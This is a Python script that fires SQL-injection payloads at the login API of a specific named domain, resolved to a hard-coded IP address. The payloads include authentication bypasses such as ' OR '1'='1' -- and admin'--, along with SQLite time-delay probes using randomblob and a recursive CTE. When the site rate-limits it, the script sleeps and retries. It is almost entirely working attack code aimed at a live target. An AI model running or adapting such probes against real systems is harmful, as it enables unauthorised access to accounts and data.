import subprocess, json, time
RES = "205.209.110.82"

def sh(args, t=45):
    p = subprocess.run(args, capture_output=True, text=True, timeout=t)
    return (p.stdout or "") + (p.stderr or "")

def post_login(u, p):
    args = ["curl","-s","-k","-m","30","--resolve",f"g.hotkey.top:443:{RES}","-X","POST",
            "https://g.hotkey.top/api/login","-H","Content-Type: application/json",
            "-H","User-Agent: Mozilla/5.0","--data-binary",json.dumps({"username":u,"password":p}),
            "-w","\nCODE:%{http_code} TIME:%{time_total}"]
    return sh(args)

tests = [
 ("base",      "zztest1", "zzpass1"),
 ("or_true",   "' OR '1'='1' -- ", "x"),
 ("admin_dash","admin'-- ", "x"),
 ("or_1_1",    "' OR 1=1-- ", "x"),
 ("sqlite_slow","' AND 1=randomblob(300000000) -- ", "x"),
 ("sqlite_cte","' AND (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<3000000) SELECT count(*) FROM c)>0 -- ", "x"),
 ("admin_true","admin' OR '1'='1' -- ", "x"),
 ("quote_only","'", "x"),
 ("dq_only",   '"', "x"),
 ("backslash","\\", "x"),
]
for tag,u,p in tests:
    r = post_login(u,p)
    body = r.split("\nCODE:")[0][:200].replace("\n"," ")
    code = r.split("CODE:")[-1].strip().replace("\n"," ")
    print(f"{tag:12s} u={u!r} -> {body} | {code}", flush=True)
    if code.startswith("429"):
        print("HIT429 -> sleep 75 and retry once", flush=True)
        time.sleep(75)
        r = post_login(u,p)
        body = r.split("\nCODE:")[0][:200].replace("\n"," ")
        code = r.split("CODE:")[-1].strip().replace("\n"," ")
        print(f"{tag:12s} RETRY -> {body} | {code}", flush=True)
        if code.startswith("429"):
            print("STILL 429 -> stop", flush=True)
            break
    time.sleep(1.5)
print("DONE")
